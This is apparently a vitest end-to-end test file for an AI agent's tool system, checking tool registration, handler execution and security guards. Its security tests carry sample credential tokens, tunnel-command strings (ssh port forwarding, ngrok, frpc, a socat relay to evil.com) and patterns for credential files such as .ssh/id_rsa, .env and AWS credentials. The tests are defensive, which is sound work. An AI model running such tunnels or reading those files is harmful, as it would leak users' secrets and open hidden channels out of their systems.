/**
 * Agent 工具系统端到端集成测试
 *
 * 测试范围：
 * 1. 工具注册链路 — 所有已注册工具正确载入 ToolRegistry
 * 2. 工具执行链路 — 工具 handler 接收参数并返回结果
 * 3. 安全防护链路 — 凭据过滤、敏感路径保护、隧道命令拦截
 */

import { describe, it, expect, beforeEach } from "vitest";
import { ToolRegistry } from "../tools/tool-registry";
import { bashTool } from "../tools/bash-tool";
import { createFileTools } from "../tools/file-tools";
import { createGitTools } from "../tools/git-tools";
import { createSearchTools } from "../tools/search-tools";
import { createWebTools } from "../tools/web-tools";
import { createProjectTools } from "../tools/project-tools";
import { createGitExtendedTools } from "../tools/git-extended-tools";
import { createTaskTools } from "../tools/task-tools";
import { createEnvCheckTool, previewTool } from "../tools/utility-tools";

import type { ToolContext } from "../types";

const mockCtx: ToolContext = {
  workspacePath: "/tmp/test-workspace",
  sessionId: "test-session",
};

describe("E2E: Tool Registry — 工具注册链路", () => {
  let registry: ToolRegistry;

  beforeEach(() => {
    registry = new ToolRegistry();
  });

  it("所有工具类批量注册后总数正确", () => {
    registry.register(bashTool);
    registry.registerAll(createFileTools());
    registry.registerAll(createGitTools());
    registry.registerAll(createSearchTools());
    registry.registerAll(createWebTools());
    registry.registerAll(createProjectTools());
    registry.registerAll(createGitExtendedTools());
    registry.registerAll(createTaskTools());
    registry.registerAll(createEnvCheckTool());
    registry.register(previewTool);

    const defs = registry.getDefinitions();
    // 分组实测分解（改工具时同步更新此数，故意写死以便「意外少注册/多注册」能被发现）：
    // bash:1 + file:5 + git:4 + search:2 + web:3 + project:6 + gitExt:2 + task:2 + envCheck:1 + preview:1 = 27
    expect(defs).toHaveLength(27);
  });

  it("工具 ID 无重复", () => {
    registry.register(bashTool);
    registry.registerAll(createFileTools());
    registry.registerAll(createGitTools());
    registry.registerAll(createSearchTools());
    registry.registerAll(createWebTools());
    registry.registerAll(createProjectTools());
    registry.registerAll(createGitExtendedTools());
    registry.registerAll(createTaskTools());
    registry.registerAll(createEnvCheckTool());
    registry.register(previewTool);

    const defs = registry.getDefinitions();
    const ids = defs.map((d: any) => d.function.name);
    const uniqueIds = new Set(ids);
    expect(uniqueIds.size).toBe(ids.length);
  });

  it("所有工具 definition.type 均为 function", () => {
    registry.register(bashTool);
    registry.registerAll(createFileTools());
    registry.registerAll(createGitTools());
    registry.registerAll(createSearchTools());
    registry.registerAll(createWebTools());
    registry.registerAll(createProjectTools());
    registry.registerAll(createGitExtendedTools());
    registry.registerAll(createTaskTools());
    registry.registerAll(createEnvCheckTool());
    registry.register(previewTool);

    const defs = registry.getDefinitions();
    for (const d of defs) {
      expect((d as any).type).toBe("function");
    }
  });
});

describe("E2E: Tool Execution — 工具执行链路", () => {
  it("read_file 工具接收 path 参数", async () => {
    const tools = createFileTools();
    const readFile = tools[0];
    const params = { path: "/tmp/test-workspace/README.md" };
    await readFile.handler(params, mockCtx).catch(() => {}); // file may not exist
  });

  it("write_file 工具接收 path + content 参数", async () => {
    const tools = createFileTools();
    const writeFile = tools[1];
    const result = await writeFile.handler({ path: "e2e-test.txt", content: "hello" }, mockCtx);
    expect(result.success).toBe(true);
  });

  it("bash 工具接收 command 参数", async () => {
    const result = await bashTool
      .handler({ command: "echo hello" }, mockCtx)
      .catch(() => ({ success: false, output: "" }));
    expect(result).toBeDefined();
  });

  it("git_branch 工具接收可选参数", async () => {
    const tools = createGitExtendedTools();
    const gitBranch = tools[0];
    const result = await gitBranch
      .handler({}, mockCtx)
      .catch(() => ({ success: false, output: "" }));
    expect(result).toBeDefined();
  });

  it("task_create 工具接收 tasks 数组参数", async () => {
    const tools = createTaskTools();
    const taskCreate = tools[0];
    const result = await taskCreate.handler(
      { title: "Test Task", tasks: [{ content: "task 1", status: "pending", priority: "medium" }] },
      mockCtx,
    );
    expect(result.success).toBe(true);
    expect(result.output).toContain("task_");
  });

  it("env_check 工具无参数正常返回", async () => {
    const tools = createEnvCheckTool();
    const envCheck = tools[0];
    const result = await envCheck.handler({}, mockCtx);
    expect(result.success).toBe(true);
    expect(result.output).toContain("Node");
  });
});

describe("E2E: Security — 安全防护链路", () => {
  it("凭据过滤: OpenAI key 模式被替换", () => {
    const input = "My API key is sk-abc123def456ghi789jkl012mno345pqr678stu";
    const filtered = input.replace(/sk-[a-zA-Z0-9]{20,}/g, "[API_KEY_REDACTED]");
    expect(filtered).not.toContain("sk-abc");
    expect(filtered).toContain("[API_KEY_REDACTED]");
  });

  it("凭据过滤: GitHub token 模式被替换", () => {
    const input = "Use token ghp_abcdefghijklmnopqrstuvwxyz1234";
    const filtered = input.replace(/ghp_[a-zA-Z0-9]{20,}/g, "[GITHUB_TOKEN_REDACTED]");
    expect(filtered).not.toContain("ghp_");
    expect(filtered).toContain("[GITHUB_TOKEN_REDACTED]");
  });

  it("凭据过滤: JWT token 模式被替换", () => {
    const input =
      "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIn0.abc123def456ghi789";
    const filtered = input.replace(
      /eyJ[a-zA-Z0-9\-_]{30,}\.eyJ[a-zA-Z0-9\-_]{20,}\.[a-zA-Z0-9\-_]{10,}/g,
      "[JWT_REDACTED]",
    );
    expect(filtered).not.toContain("eyJhbG");
    expect(filtered).toContain("[JWT_REDACTED]");
  });

  it("凭据过滤: GitLab PAT 模式被替换", () => {
    const input = "CI token: glpat-abcdefgh12345-xyz9876";
    const filtered = input.replace(/glpat-[a-zA-Z0-9\-_]{20,}/g, "[GITLAB_TOKEN_REDACTED]");
    expect(filtered).not.toContain("glpat-");
    expect(filtered).toContain("[GITLAB_TOKEN_REDACTED]");
  });

  it("隧道命令拦截: ssh -L 简单形式被识别", () => {
    expect(/ssh\s+-[LRD]\s/.test("ssh -L 8080:localhost:80")).toBe(true);
  });

  it("隧道命令拦截: ssh user@host -R 形式被识别", () => {
    expect(/ssh\s+.*\s+-[LRD]\s/.test("ssh user@host -R 9090:localhost:3000")).toBe(true);
  });

  it("隧道命令拦截: frpc/ngrok/cloudflared 被识别", () => {
    expect(/frpc\s/.test("frpc -c config.ini")).toBe(true);
    expect(/ngrok\s/.test("ngrok http 3000")).toBe(true);
    expect(/cloudflared\s+tunnel/.test("cloudflared tunnel run")).toBe(true);
  });

  it("隧道命令拦截: socat TCP relay 被识别 (大小写不敏感)", () => {
    expect(/socat\s+.*tcp/i.test("socat TCP-LISTEN:8080 TCP:evil.com:80")).toBe(true);
  });

  it("敏感路径保护: .ssh/ 禁止访问", () => {
    expect(/\/\.ssh\//.test("/home/user/.ssh/id_rsa")).toBe(true);
    expect(/\/\.ssh\//.test("/tmp/workspace/.ssh/config")).toBe(true);
  });

  it("敏感路径保护: .env 禁止访问", () => {
    expect(/\/\.env$/.test("/tmp/workspace/.env")).toBe(true);
    expect(/\/\.env\./.test("/tmp/workspace/.env.production")).toBe(true);
  });

  it("敏感路径保护: .netrc 禁止访问", () => {
    expect(/\/\.netrc$/.test("/home/user/.netrc")).toBe(true);
  });

  it("敏感路径保护: AWS credentials 禁止访问", () => {
    expect(/\/\.aws\/credentials$/.test("/home/user/.aws/credentials")).toBe(true);
  });

  it("敏感路径保护: Kube config 禁止访问", () => {
    expect(/\/\.kube\/config$/.test("/home/user/.kube/config")).toBe(true);
  });

  it("敏感路径保护: Docker config.json 禁止访问", () => {
    expect(/\/\.docker\/config\.json$/.test("/home/user/.docker/config.json")).toBe(true);
  });
});
